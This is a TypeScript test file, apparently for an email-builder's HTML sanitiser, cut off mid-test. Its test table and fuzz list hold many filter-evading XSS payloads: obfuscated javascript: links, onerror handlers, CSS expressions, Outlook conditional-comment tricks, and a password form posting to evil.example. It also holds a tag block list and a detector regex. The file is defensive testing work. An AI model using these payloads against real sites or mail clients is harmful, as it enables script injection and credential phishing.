// Pasted HTML: what an attacker tries, what a careless editor leaves, and what an old platform's email really looks like.
// A real HTML parser (jsdom's) reads what comes out and looks for anything that could run, fetch or send, so
// the cleaner's own idea of a tag is never what it's judged by.
import { describe, expect, it } from "vitest";
import { attrWords, cleanCss, cleanEmailHtml } from "./clean";
import { fillFrozen, freezeEmail, previewEmail, valuesFor } from "./email";
import { contrast } from "./render";
import { type BrandLook, DEFAULT_THEME, type Person } from "./types";

const LOOK: BrandLook = { name: "Northwind Studio", logoUrl: null, theme: DEFAULT_THEME, company: "Northwind Studio Ltd", companyNo: "01234567", registeredOffice: "1 Example Street, Exampletown", postalAddress: "1 Example Street, Exampletown", privacyUrl: null };
const ADA: Person = { email: "ada@acme.example", firstName: "Ada", lastName: "Lovelace", attrs: { city: "Exampletown" } }, AT = { now: new Date("2026-12-29T10:00:00Z"), timeZone: "Europe/London" };
const FIELDS = [{ key: "city", label: "City", type: "text" as const }], TOKEN = "1-1-aaaaaaaaaaaaaaaaaaaaaaaa", LEAVE = "https://links.northwind.example/e/u/{{k}}";
const frozenOf = (html: string) => freezeEmail({ content: { subject: "Hello {{first_name|there}}", preview: "", design: null, html }, look: LOOK, fields: FIELDS, from: "Northwind Studio", replyTo: null, linkHost: "links.northwind.example", opens: true, utm: null });
const parse = (html: string) => new DOMParser().parseFromString(html, "text/html");
const clean = (html: string) => cleanEmailHtml(html).html;

/* ---------- the reader ---------- */
/** CSS with comments gone, escapes read and no spaces, and words in quotes only where they're an address. Written apart from the cleaner's own. */
function cssWords(css: string): string {
  let out = "";
  for (let i = 0; i < css.length; i++) {
    const c = css[i];
    if (css.startsWith("/*", i)) { const e = css.indexOf("*/", i + 2); if (e < 0) break; i = e + 1; continue; }
    if (c === "\\") { const m = /^\\([0-9a-f]{1,6})\s?/i.exec(css.slice(i, i + 9)); if (m) { out += String.fromCodePoint(Math.min(parseInt(m[1], 16) || 1, 0x10ffff)); i += m[0].length - 1; } else out += css[++i] ?? ""; continue; }
    if (c === '"' || c === "'") { let j = i + 1; while (j < css.length && css[j] !== c && css[j] !== "\n") j += css[j] === "\\" ? 2 : 1; if (/(?:\(|@import)$/i.test(out.trimEnd())) out += css.slice(i, j + 1).replace(/\\\n/g, "").replace(/\\([0-9a-f]{1,6})\s?/gi, (_m, x: string) => String.fromCodePoint(Math.min(parseInt(x, 16) || 1, 0x10ffff))); i = j; continue; }
    out += c;
  }
  return out.replace(/[\u0000-\u0020\u007f-\u00a0\u00ad\u200b-\u200f\u2028-\u202f\u2060-\u206f\ufeff]+/g, "").toLowerCase();
}
const badCss = (css: string): boolean => { const w = cssWords(css); return /expression\(|(?:^|[;{])(?:-ms-)?behavior:|-moz-binding|(?:java|vb|live)script:|url\(["']?data:(?!image\/(?:png|gif|jpe?g|webp)[;,])|@import(?!(?:url\()?["']?(?:https?:)?\/\/fonts\.googleapis\.com\/)/.test(w); };
const GOES = new Set("script iframe frame frameset object embed applet form input button textarea select svg math base template noscript video audio portal canvas xmp plaintext marquee details dialog slot keygen isindex bgsound layer image animate set foreignobject".split(" "));
const PLACES = new Set(["href", "src", "srcset", "background", "poster", "cite", "data", "longdesc", "xlink:href", "o:href", "lowsrc", "dynsrc"]);
/** Everything in some HTML that could run, fetch or send something, in what only Outlook reads as well. */
function dangers(html: string, outlook = false): string[] {
  const doc = parse(html), out: string[] = [];
  for (const e of doc.querySelectorAll("*")) {
    const name = e.localName.toLowerCase();
    if (GOES.has(name) && !(outlook && name === "noscript")) out.push(`<${name}>`);
    if (name === "link" && !/^https:\/\/fonts\.googleapis\.com\//.test(e.getAttribute("href") ?? "")) out.push(`<link ${e.getAttribute("href")}>`);
    if (name === "meta" && /refresh|cookie|policy/i.test(e.getAttribute("http-equiv") ?? "")) out.push("<meta refresh>");
    if (name === "style" && badCss(e.textContent ?? "")) out.push(`sheet ${e.textContent}`);
    for (const a of e.attributes) {
      const key = a.name.toLowerCase();
      if (/^on/.test(key) || /^(?:srcdoc|formaction|action|ping|manifest)$/.test(key) || (key === "style" && badCss(a.value))) out.push(`${name} ${key}="${a.value}"`);
      for (const one of key === "srcset" ? a.value.split(",") : [a.value]) {
        const s = one.replace(/[\u0000-\u0020\u007f-\u00a0\u00ad\u200b-\u200f\u2028-\u202f\u2060-\u206f\ufeff]+/g, "").toLowerCase(), scheme = /^([a-z][a-z0-9+.-]*):/.exec(s)?.[1];
        if (PLACES.has(key) ? scheme && !["http", "https", "mailto", "tel", "sms"].includes(scheme) && !/^data:image\/(?:png|gif|jpe?g|webp)[;,]/.test(s) : /^(?:java|vb|live)script:/.test(s)) out.push(`${name} ${key}="${a.value}"`);
      }
    }
  }
  const walk = doc.createTreeWalker(doc, NodeFilter.SHOW_COMMENT);
  for (let n = walk.nextNode() as Comment | null; n; n = walk.nextNode() as Comment | null) { const m = /^\[if[^\]]*\]>/i.exec(n.data); if (m && !outlook) out.push(...dangers(n.data.slice(m[0].length).replace(/<!\[endif\]\s*$/i, ""), true).map((x) => `in Outlook: ${x}`)); }
  return out;
}
/** What a browser makes of a style="…": the last word counts, an important one more than the others, and what leaves a bracket, a quote or a note open swallows the rest. */
function heard(css: string): Record<string, string> {
  const out: Record<string, string> = {}, firm = new Set<string>(), open: string[] = [];
  let one = "";
  const end = () => { const m = /^\s*([\w-]+)\s*:\s*([\s\S]*?)\s*(!\s*important)?\s*$/i.exec(one); one = ""; if (m && (m[3] || !firm.has(m[1]))) { out[m[1]] = m[2]; if (m[3]) firm.add(m[1]); } };
  for (let i = 0; i < css.length; i++) {
    const c = css[i], close = { "(": ")", "[": "]", "{": "}", "'": "'", '"': '"' }[c], last = open[open.length - 1], quoted = last === "'" || last === '"';
    if (c === "\\") { one += c + (css[++i] ?? ""); continue; }
    if (!quoted && css.startsWith("/*", i)) { const e = css.indexOf("*/", i + 2); if (e < 0) break; i = e + 1; continue; }
    if (c === last) open.pop(); else if (close && !quoted) open.push(close);
    if (c === ";" && !open.length) end(); else one += c;
  }
  end();
  return out;
}
/** The words somebody would read. */
const words = (html: string): string => { const d = parse(html); d.querySelectorAll("style,title").forEach((e) => e.remove()); return (d.body.textContent ?? "").replace(/\s+/g, " ").trim(); };
const hides = (e: Element): boolean => (e.hasAttribute("hidden") || /display\s*:\s*none/i.test(e.getAttribute("style") ?? "")) && !/display:block\s*!important/.test(e.getAttribute("style") ?? "");
/** Our own footer: its link can be seen, and nothing comes after it. */
function footerShows(html: string): boolean {
  const doc = parse(html), link = [...doc.querySelectorAll(`a[href="${LEAVE}"]`)].filter((a) => a.textContent === "Choose what you get").pop();
  if (!link || !/Exampletown\.$/.test((doc.body.textContent ?? "").trimEnd())) return false;
  for (let e: Element | null = link; e; e = e.parentElement) if (hides(e)) return false;
  return true;
}

/* ---------- hostile ---------- */
/** [what it is, the HTML, the words of it that stay] */
const TRICKS: [string, string, string][] = [
  ["a script", "<script>alert(1)</script>Hello", "Hello"],
  ["a script from elsewhere, in capitals", "<SCRIPT SRC=//evil.example/x.js></SCRIPT>Hello", "Hello"],
  ["a script inside a script's name", "<scr<script>ipt>alert(1)</scr</script>ipt>Hello", "ipt>alert(1)ipt>Hello"],
  ["a slash for a space", '<script/x src="https://evil.example/x.js"></script>Hello', "Hello"],
  ["a script that never ends", "Hello<script>alert(1)", "Hello"],
  ["two brackets", "<<script>alert(1);//<</script>Hello", "<Hello"],
  ["a zero character in the name", "<scr\u0000ipt>alert(1)</scr\u0000ipt>Hello", "Hello"],
  ["an error handler", "<img src=x onerror=alert(1)>Hello", "Hello"],
  ["a handler with slashes for spaces", "<img/onerror=alert(1)/src=x>Hello", "Hello"],
  ["a handler with nothing before it", '<img src="x"onerror="alert(1)">Hello', "Hello"],
  ["a handler on its own line", "<img src=x onerror\n=\nalert(1)>Hello", "Hello"],
  ["a quote too many", '<img """><script>alert(1)</script>">Hello', '">Hello'],
  ["a handler on the body", "<body onload=alert(1)>Hello", "Hello"],
  ["a handler of a kind to come", '<p onsomethingnew="alert(1)" OnMouseOver="alert(1)">Hello</p>', "Hello"],
  ["a handler that focuses itself", "<a id=x tabindex=1 onfocus=alert(1) autofocus>Hello</a>", "Hello"],
  ["the same attribute twice", '<a href="https://a.example" href="javascript:alert(1)">Hello</a>', "Hello"],
  ["a script for an address", '<a href="javascript:alert(1)">Hello</a>', "Hello"],
  ["in mixed letters", '<a href="jAvAsCrIpT:alert(1)">Hello</a>', "Hello"],
  ["with a space first", '<a href="  javascript:alert(1)">Hello</a>', "Hello"],
  ["with a tab in it", '<a href="java\tscript:alert(1)">Hello</a>', "Hello"],
  ["with a line in it", '<a href="java&#10;script:alert(1)">Hello</a>', "Hello"],
  ["with a character nobody sees", '<a href="\u0001java\u200bscript:alert(1)">Hello</a>', "Hello"],
  ["in numbers", '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">Hello</a>', "Hello"],
  ["in numbers with no semicolon", '<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#58window.x()">Hello</a>', "Hello"],
  ["in numbers with many noughts", '<a href="&#00000000000106;avascript:alert(1)">Hello</a>', "Hello"],
  ["with its colon spelled out", '<a href="javascript&colon;alert(1)">Hello</a>', "Hello"],
  ["with a tab spelled out", '<a href="java&Tab;script&colon;alert(1)">Hello</a>', "Hello"],
  ["another language", '<a href="vbscript:msgbox(1)">Hello</a>', "Hello"],
  ["a page in the address", '<a href="data:text/html,<script>alert(1)</script>">Hello</a>', "Hello"],
  ["the same, in code", '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Hello</a>', "Hello"],
  ["in a picture's address", '<img src="javascript:alert(1)" alt="x">Hello', "Hello"],
  ["in one of several addresses", '<img srcset="https://a.example/p.png 1x, javascript:alert(1) 2x" alt="x">Hello', "Hello"],
  ["behind a table", '<table background="javascript:alert(1)"><tr><td>Hello</td></tr></table>', "Hello"],
  ["a picture that's a page of its own", '<img src="data:image/svg+xml,<svg onload=alert(1)>" alt="x">Hello', "Hello"],
  ["a page written into a frame", '<iframe srcdoc="<script>alert(1)</script>"></iframe>Hello', "Hello"],
  ["a frame", '<iframe src="https://evil.example">inside</iframe>Hello', "Hello"],
  ["a frameset", '<frameset><frame src="https://evil.example"></frameset>Hello', "Hello"],
  ["an object", '<object data="https://evil.example/x.swf"><p>inside</p></object>Hello', "Hello"],
  ["an embed", '<embed src="https://evil.example/x.swf">Hello', "Hello"],
  ["a drawing with a handler", "<svg onload=alert(1)></svg>Hello", "Hello"],
  ["a script in a drawing", "<svg><script>alert(1)</script></svg>Hello", "Hello"],
  ["a link in a drawing", '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>Hello', "Hello"],
  ["a drawing that changes an address", '<svg><animate attributeName="href" to="javascript:alert(1)"/></svg>Hello', "Hello"],
  ["a sheet that isn't one, in a drawing", "<svg><style><img src=x onerror=alert(1)></style></svg>Hello", "Hello"],
  ["the same, in a formula", "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">", ""],
  ["a formula that's a link", '<math href="javascript:alert(1)">x</math>Hello', "Hello"],
  ["a style that runs", '<div style="width:expression(alert(1))">Hello</div>', "Hello"],
  ["with a comment in it", '<div style="width:exp/**/ression(alert(1))">Hello</div>', "Hello"],
  ["with an escape in it", '<div style="width:e\\78 pression(alert(1))">Hello</div>', "Hello"],
  ["with its bracket spelled out", '<div style="width:expression&lpar;alert(1)&rpar;">Hello</div>', "Hello"],
  ["a script behind something", '<div style="background:url(javascript:alert(1))">Hello</div>', "Hello"],
  ["the same, in quotes", '<div style="background:url(&quot;java\\\nscript:alert(1)&quot;)">Hello</div>', "Hello"],
  ["a behaviour", '<div style="behavior:url(#default#time2)">Hello</div>', "Hello"],
  ["a binding", '<div style="-moz-binding:url(https://evil.example/x.xml#x)">Hello</div>', "Hello"],
  ["a sheet that fetches another", "<style>@import 'https://evil.example/x.css';</style>Hello", "Hello"],
  ["the same with an escape", "<style>@\\69mport url(https://evil.example/x.css);</style>Hello", "Hello"],
  ["a script in a sheet", '<style>body{background:url("javascript:alert(1)")}</style>Hello', "Hello"],
  ["a sheet that ends early", "<style></style><script>alert(1)</script>Hello", "Hello"],
  ["a sheet with a comment round its end", "<style><!--</style><script>alert(1)//--></script>Hello", "Hello"],
  ["a sheet from elsewhere", '<link rel="stylesheet" href="https://evil.example/x.css">Hello', "Hello"],
  ["another page, by itself", '<meta http-equiv="refresh" content="0;url=https://evil.example">Hello', "Hello"],
  ["the same, spelled out", '<meta http-equiv="ref&#114;esh" content="0;url=javascript:alert(1)">Hello', "Hello"],
  ["a form", '<form action="https://evil.example"><input name="password"><button>Log in</button></form>Hello', "Log inHello"],
  ["a button of its own", '<button formaction="javascript:alert(1)">Press</button>Hello', "PressHello"],
  ["a picture that's a button", "<input type=image src=x onerror=alert(1)>Hello", "Hello"],
  ["a base for every address", '<base href="https://evil.example/"><a href="https://a.example">Hello</a>', "Hello"],
  ["a script only Outlook would see", "<!--[if mso]><script>alert(1)</script><![endif]-->Hello", "Hello"],
  ["a handler only Outlook would see", "<!--[if gte mso 9]><img src=x onerror=alert(1)><![endif]-->Hello", "Hello"],
  ["a script for everybody else", "<!--[if !mso]><!--><script>alert(1)</script><!--<![endif]-->Hello", "Hello"],
  ["a shape with a script", '<!--[if mso]><v:rect onclick="alert(1)" href="javascript:alert(1)"><v:fill src="javascript:alert(1)"/></v:rect><![endif]-->Hello', "Hello"],
  ["a comment that ends early", "<!--[if mso]>--><script>alert(1)</script><!--<![endif]-->Hello", "Hello"],
  ["a comment that ends in another way", "<!--[if mso]>--!><script>alert(1)</script>Hello", "Hello"],
  ["a comment that's over at once", "<!--><script>alert(1)</script>-->Hello", "-->Hello"],
  ["the same with one more dash", "<!---><script>alert(1)</script>-->Hello", "-->Hello"],
  ["a comment that joins up when something's taken out", "<!--[if mso]>-<svg></svg>-><script>alert(1)</script><![endif]-->Hello", "Hello"],
  ["a section of data", "<![CDATA[<script>alert(1)</script>]]>Hello", "alert(1)]]>Hello"],
  ["an instruction", '<?xml-stylesheet href="javascript:alert(1)"?>Hello', "Hello"],
  ["words of its own", '<!DOCTYPE html [<!ENTITY x "<script>alert(1)</script>">]>Hello', 'alert(1)">]>Hello'],
  ["a title that ends early", "<title></title><img src=x onerror=alert(1)></title>Hello", "Hello"],
  ["a title with a tag in it", "<title><img src=x onerror=alert(1)></title>Hello", "Hello"],
  ["a box to write in", "<textarea></textarea><script>alert(1)</script></textarea>Hello", "Hello"],
  ["a note for those without scripts", '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>Hello', '">Hello'],
  ["an example that isn't", "<xmp><img src=x onerror=alert(1)></xmp>Hello", "Hello"],
  ["a template", "<template><img src=x onerror=alert(1)></template>Hello", "Hello"],
  ["something that opens", "<details ontoggle=alert(1) open>Hello</details>", "Hello"],
  ["a film", "<video><source onerror=alert(1)></video><audio src=x onerror=alert(1)></audio>Hello", "Hello"],
  ["something that moves", "<marquee onstart=alert(1)>Hello</marquee>", "Hello"],
  ["everything after it as it is", "Hello<plaintext><script>alert(1)</script>", "Hello"],
  ["a call home", '<a href="https://a.example" ping="https://evil.example">Hello</a>', "Hello"],
];

describe("hostile HTML", () => {
  it.each(TRICKS)("%s", (_name, html, stays) => {
    const out = clean(html);
    expect(dangers(out), out).toEqual([]);
    expect(words(out)).toBe(stays);
    // and in the whole email, as it's kept and as somebody gets it, with our footer still there
    const { frozen } = frozenOf(html);
    expect(dangers(frozen.html)).toEqual([]);
    expect(dangers(fillFrozen(frozen, valuesFor(frozen, ADA, TOKEN, AT)).html)).toEqual([]);
    expect(footerShows(frozen.html), frozen.html).toBe(true);
    expect(clean(out)).toBe(out);
  });
  it("is known to be dangerous before it's cleaned: the reader isn't blind", () => {
    const harmless = TRICKS.filter(([, html]) => !dangers(html).length).map(([name]) => name);
    // (a browser of today does nothing with these; an old mail app may)
    expect(harmless).toEqual(["a script inside a script's name", "a zero character in the name", "the same attribute twice", "a section of data", "an instruction", "words of its own", "a title with a tag in it"]);
  });

  it.each([
    ["p{color:red;@import url(//evil.example/x.css)}h1{color:blue}", "p{color:red;}h1{color:blue}"], ["p[title='@import //evil.example/x']{color:red}h1{color:blue}", ".none{color:red}h1{color:blue}"], ["'@import url(//evil.example/x.css);{}\nh1{color:blue}", ".none{color:blue}"],
    ["@import '//fonts.googleapis.com/css?family=Lato';h1{color:blue}", "@import '//fonts.googleapis.com/css?family=Lato';h1{color:blue}"], ["@import '//fonts.googleapis.com/x' @import '//evil.example/x';h1{color:blue}", "h1{color:blue}"], ["@import '//fonts.googleapis.com.evil.example/x';h1{color:blue}", "h1{color:blue}"],
    ["a{behavior:url(x.htc);color:red}h1{color:blue}", "a{color:red}h1{color:blue}"], ["a{width:expression(alert(1))}h1{color:blue}", "a{}h1{color:blue}"], ["@media (max-width:480px){.a{background:url(data:text/html,x)}.b{width:100%}}", "@media (max-width:480px){.a{}.b{width:100%}}"],
  ])("a sheet loses what's wrong in it and nothing else: %s", (css, left) => { expect(cleanCss(css)).toBe(left); });

  it("an address goes out as it was read: a letter's name that we don't know can't mean something else to a browser", () => {
    for (const x of ["&ZeroWidthSpace;", "&InvisibleComma;", "&fjlig;", "&Tab;", "&nosuch;", "&amp;Tab;", "&#9;", "&#x09", "&colon", "&copy=2", "&#0;", "&#99999999;"]) for (const [html, name] of [[`<a href="https://a.example/${x}y">x</a>`, "href"], [`<img src="https://a.example/${x}y" width="50" alt="">`, "src"]]) {
      const read = /="([^"]*)"/.exec(html)![1], out = new DOMParser().parseFromString(clean(html), "text/html").body.firstElementChild!;
      expect(out.getAttribute(name), x).toBe(attrWords(read));
    }
  });

  it("a title is only words and a sheet only styles, even to an app that takes the tag off and leaves what's in it", () => {
    expect(clean("<title><img src=x onerror=alert(1)></title>Hi")).toBe("<title>&lt;img src=x onerror=alert(1)></title>Hi");
    expect(clean("<style>p{color:red}<img src=x onerror=alert(1)></style>Hi")).toBe("<style>p{color:red}< img src=x onerror=alert(1)></style>Hi");
  });
  it("words with quotes in them stay inside theirs when a tag is written out again", () => {
    const p = new DOMParser().parseFromString(clean(`<p title='say "hi" <b>' onclick=x lang="it's">Hi</p>`), "text/html").querySelector("p")!;
    expect([...p.attributes].map((a) => [a.name, a.value])).toEqual([["title", 'say "hi" <b>'], ["lang", "it's"]]);
  });

  /** The same every time: what fails can be looked at. */
  function* mixes(pieces: string[], n: number): Generator<string> {
    let seed = 20261229;
    const next = (most: number) => { seed = (seed + 0x6d2b79f5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) % most; };
    for (let i = 0; i < n; i++) yield Array.from({ length: 2 + next(16) }, () => pieces[next(pieces.length)]).join("");
  }
  const SCRAPS = ["<script>", "</script>", "<script ", "alert(1)", "<img src=x onerror=alert(1)>", "<img ", "src=x ", " onerror='alert(1)'", ">", "<", '"', "'", "/", "=", " ", "\n", "<!--", "-->", "--!>", "<!-->", "<!", "<![endif]-->", "<!--[if mso]>", "<!--[if !mso]><!-->", "<!--<![endif]-->", "<![if !mso]>", "<![endif]>", "<![CDATA[", "<?", "<style>", "</style>", "@import url(//evil.example/x.css);", "p{color:red}", "url(javascript:alert(1))", "\\65xpression(1)", "/*", "*/", "<title>", "</title>", "<textarea>", "</textarea>", "<noscript>", "</noscript>", "<svg>", "</svg>", "<math>", "</math>", '<a href="javascript:alert(1)">', "<a href='java&Tab;script&colon;alert(1)'>", "</a>", "<a ", "href=", "javascript:alert(1)", '<div style="', "behavior:url(#x)", '">', "<div>", "</div>", "<div hidden>", '<div style="display:none">', "<table>", "<tr>", "<td>", "</td>", "</tr>", "</table>", "<p>", "</p>", "<b>", "</b>", "<span style='display:none'>", "</span>", "<body onload=alert(1)>", "</body>", "<html>", "</html>", "<head>", "</head>", "<meta http-equiv=refresh content=0>", "<base href=//evil.example>", "<form action=x>", "<select>", "<o:p>", "words", "&", "{{unsubscribe}}", "*|FNAME|*", "{{first_name|there}}", "{{first_name}}", "{{", "}}", "{", "}", '<a href="*|UNSUB|*">', '<a href="{{webversion}}">', "View it in your browser", "{unsubscribe}", "<unsubscribe>", "<plaintext>", "<table/>", "<caption>"];
  it("nothing gets through in 1,500 mixes of the lot, our footer always shows, and cleaning twice changes nothing", () => {
    for (const html of mixes(SCRAPS, 1500)) {
      const out = clean(html), { frozen } = frozenOf(html);
      expect(dangers(out), JSON.stringify(html)).toEqual([]);
      expect(dangers(frozen.html), JSON.stringify(html)).toEqual([]);
      expect(footerShows(frozen.html), JSON.stringify(html)).toBe(true);
      expect(clean(out), JSON.stringify(html)).toBe(out);
      // whatever Amazon would fill in is one of ours: anything else and the email is never sent
      for (const s of [frozen.html, frozen.text, frozen.subject]) expect(s.replace(/\{\{(?:[ht]\d+|k)\}\}/g, "~"), JSON.stringify(html)).not.toMatch(/\{\{|\}\}|\{~|~\}/);
    }
  }, 60_000);

  it("half a megabyte of anything takes no more than a moment", () => {
    const L = 500_000, lots = (s: string) => s.repeat(Math.ceil(L / s.length)).slice(0, L);
    for (const s of ["<", "<a ", "</", "<!--", "<!--[if mso]>", "{{", "{{ ", "{{first_name}}", "{{{", "<div ", "<b><i>", "<p>", "*|FNAME|*", "%%x%% ", "[[", "&#", "{%", "<td>", "<table>", "<style>", "<svg>", "<b>hi {{x}}</b> ", '<a href="*|ARCHIVE|*">x</a> can’t see this? ', "<img>", '<p title="{{x}}">', "<a href=#>"]) {
      const from = performance.now();
      previewEmail({ content: { subject: "", preview: "", design: null, html: lots(s) }, look: LOOK, fields: [] }, ADA, AT);
      expect(performance.now() - from, s).toBeLessThan(5_000);
    }
    const deep = `${"<b>".repeat(60_000)}${"<i>".repeat(60_000)}${"</b>".repeat(60_000)}`, from = performance.now();
    frozenOf(deep);
    expect(performance.now() - from).toBeLessThan(5_000);
  }, 120_000);
  it("nor does one tag with more said of it than anybody means: what it says first is kept, and it still leads where it did", () => {
    const from = performance.now(), many = Array.from({ length: 60_000 }, (_, i) => `a${i}=1`).join(" "), out = previewEmail({ content: { subject: "", preview: "", design: null, html: `<a href="https://northwind.example/book" ${many} onclick="x()">Book</a>` }, look: LOOK, fields: [] }, ADA, AT).html;
    expect(performance.now() - from).toBeLessThan(5_000); expect(out).toMatch(/<a href="https:\/\/northwind\.example\/book"[^>]*>Book</); expect(out).not.toMatch(/onclick|a59999/);
  }, 60_000);
});

/* ---------- broken ---------- */
describe("broken HTML", () => {
  it.each([
    ["nothing closed", "<table><tr><td>One<td>Two<tr><td>Three"],
    ["closed in the wrong order", "<b><i>One</b> two</i> three"],
    ["closed too often", "One</div></div></table> two"],
    ["a cell with no table", "<td>One</td><td>Two</td>"],
    ["attributes without quotes", "<p align=center class=big data-x=1>One</p>"],
    ["a quote that's never closed", '<p title="One>Two</p><p>Three</p>'],
    ["less than", "5 < 6 and <3 and 7 > 6"],
    ["entities without an end", "Fish &amp chips &copy 2026 &nbsp; R&D AT&T &unknown;"],
    ["two bodies", "<html><body><p>One</p></body><body><p>Two</p></body></html>"],
    ["words after the end", "<html><body><p>One</p></body></html><p>Two</p>"],
    ["words before the start", "<p>One</p><html><body><p>Two</p></body></html>"],
    ["tags nobody knows", "<my-card>One</my-card> <blink>two</blink>"],
    ["what a word processor pastes", '<p class=MsoNormal><span lang=EN-GB style="mso-fareast-language:EN-US">One<o:p></o:p></span></p><![if !supportLists]><span>·</span><![endif]>Two'],
    ["emoji and other letters", "<p>Olá 👋🏽 Zoë, 東京 שלום</p>"],
  ])("%s keeps its words", (_name, html) => {
    expect(words(clean(html))).toBe(words(html));
    const { frozen } = frozenOf(html), said = words(html).replace(/\s+/g, "");
    expect(words(frozen.html).replace(/\s+/g, "").startsWith(said)).toBe(true);
    expect(frozen.text.replace(/\s+/g, "").startsWith(said)).toBe(true);
    expect(footerShows(frozen.html)).toBe(true);
  });
  it("whatever is left open or hidden, the footer isn't in it", () => {
    for (const html of ["Hi<div style='display:none'>", "Hi<div style='display:none'><table><tr><td></div>", "<div hidden><body>Hi", "Hi<span style='display:none'><div></span>", "Hi<div style='display:none'/>", "<table><tr><td>Hi<td style='display:none'>", "Hi<!--", "Hi<!--[if mso]>", "Hi<title>", "Hi<style>", "Hi<b style='display:none'><p>x</p>", "<p style='display:none'>Hi", "<html><body><p>Hi</p></body></html><html style='display:none'><body style='display:none'>"]) expect(footerShows(frozenOf(html).frozen.html), html).toBe(true);
    // Outlook hides everything until it's told to stop
    expect(frozenOf("<!--[if !mso]><!-->Hi").frozen.html).toMatch(/Hi<!--<!\[endif\]--><!--\[if mso\]><table/);
    expect(frozenOf("<![if !mso]>Hi").frozen.html).toMatch(/Hi<!--<!\[endif\]--><!--\[if mso\]><table/);
    expect(frozenOf("<!--[if !mso]><!-->Hi<!--<![endif]-->").frozen.html).toMatch(/Hi<!--<!\[endif\]--><!--\[if mso\]><table/);
  });
  it("a page that cuts its own end off doesn't cut off ours, not even with something left open in its style", () => {
    for (const left of ["", "x:(", "x:[", "x:{", "x:'", 'x:"', "/*", "background:url(x"]) {
      const { html } = frozenOf(`<html><body style="display:flex;height:99px!important;overflow:hidden;${left.replace(/"/g, "&quot;")}"><p>Hi</p></body></html>`).frozen;
      expect(heard(attrWords(/<body [^>]*style="([^"]*)"/.exec(html)![1])), left).toMatchObject({ display: "block", height: "auto", "max-height": "none" });
    }
  });
  it("the footer stands on the page's own colour when it says one, in words that can be read there, and on the brand's when it doesn't", () => {
    const own = (e: Element | null, what: string) => new RegExp(`(?:^|;)${what}:(#[0-9a-f]{6})\\s*!important`).exec(e?.getAttribute("style") ?? "")?.[1] ?? "nothing";
    // (Outlook has a cell of its own for it)
    const foot = (body: string) => {
      const { html } = frozenOf(`<html><body ${body}><p>Hi</p></body></html>`).frozen, doc = parse(html), back = own(doc.querySelector("body > .k-foot"), "background");
      expect(html.replace(/\{\{(?:h\d+|k)\}\}/g, ""), body).not.toMatch(/\{\{|\}\}/);                // (what isn't ours to fill in would stop the whole email)
      return [/.*<!--\[if mso\]><table [^>]*><tr><td [^>]*bgcolor="([^"]*)"/s.exec(html)?.[1], back, contrast(own(doc.querySelector(`a[href="${LEAVE}"]`), "color"), back) >= 4.5];
    };
    for (const [body, want] of [['bgcolor="#EEF2FF"', "#eef2ff"], ['style="margin:0;background-color:#fafafa;"', "#fafafa"], ['bgcolor="#ffffff" style="background: #000 url(https://a.example/p.png)"', "#000000"], ['style="background-color:rgb(244, 244, 244)"', "#f4f4f4"], ['style="background:#fff;background-color:#123456"', "#123456"]]) expect(foot(body), body).toEqual([want, want, true]);
    // a middling one, where neither black nor white is far away; and one that tries to get out of its quotes
    expect(foot('bgcolor="#777777"')).toEqual(["#777777", "#777777", true]);
    const out = `bgcolor='#fff" onload=alert(1) x="'`; expect(foot(out)).toEqual(["#ffffff", "#ffffff", true]); expect(dangers(frozenOf(`<body ${out}>Hi`).frozen.html)).toEqual([]);
    for (const body of ["", 'bgcolor="white"', 'style="background:transparent"', 'bgcolor="#12345"', 'style="background-color:{{first_name}}"']) expect(foot(body), body).toEqual([DEFAULT_THEME.back, DEFAULT_THEME.back, true]);
  });
});

/* ---------- as it was designed ---------- */
const DESIGNED = `<!doctype html>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:v="urn:schemas-microsoft-com:vml" xmlns:o="urn:schemas-microsoft-com:office:office" lang="en">
<head>
<title>The new timetable</title>
<!--[if !mso]><!--><meta http-equiv="X-UA-Compatible" content="IE=edge"><!--<![endif]-->
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<!--[if mso]><noscript><xml><o:OfficeDocumentSettings><o:AllowPNG/><o:PixelsPerInch>96</o:PixelsPerInch></o:OfficeDocumentSettings></xml></noscript><![endif]-->
<!--[if lte mso 11]><style type="text/css">.group-fix { width:100% !important; }</style><![endif]-->
<link href="https://fonts.googleapis.com/css?family=Montserrat:400,700" rel="stylesheet" type="text/css">
<style type="text/css">
  /* phones */
  @media only screen and (max-width:480px) { .col { width:100% !important; } td[class~="stack"] > p { display:block; } }
  @font-face { font-family:"Own"; src:url("https://northwind.example/own.woff2") format("woff2"); }
  .hero { background:#0f766e url('https://northwind.example/hero.jpg') no-repeat; }
</style>
</head>
<body class="body" style="margin:0;padding:0;background-color:#e8eef0;" bgcolor="#e8eef0">
<div style="display:none;max-height:0;overflow:hidden;">Three new classes&nbsp;&zwnj;&nbsp;&zwnj;</div>
<!--[if mso | IE]><table align="center" width="600"><tr><td><![endif]-->
<table align="center" border="0" cellpadding="0" cellspacing="0" role="presentation" style="width:100%;max-width:600px"><tbody><tr>
<td class="hero stack" valign="top" style="font-family:'Montserrat', Arial, sans-serif;font-size:16px;padding:20px 32px">
<img alt="Three people stretching" height="auto" src="https://northwind.example/p.png" style="display:block;width:100%" width="536">
<h1 style='font-size:28px'>Hello</h1><p>Early <b>&amp;</b> late.</p>
<!--[if mso]><v:roundrect href="https://northwind.example/timetable" style="height:44px;width:200px" arcsize="50%" fillcolor="#0f766e"><w:anchorlock/><center>See it</center></v:roundrect><![endif]-->
<!--[if !mso]><!--><a href="https://northwind.example/timetable?week=1&amp;from=email" target="_blank" style="background:#0f766e;color:#fff">See it</a><!--<![endif]-->
</td></tr></tbody></table>
<!--[if mso | IE]></td></tr></table><![endif]-->
</body>
</html>`;
describe("what's harmless", () => {
  it("stays letter for letter: tables, sheets, media queries, fonts, and what only Outlook reads", () => {
    expect(cleanEmailHtml(DESIGNED)).toEqual({ html: DESIGNED, removed: [], swapped: [] });
  });
  it("is all still there in the email, with only the links changed and our own things added", () => {
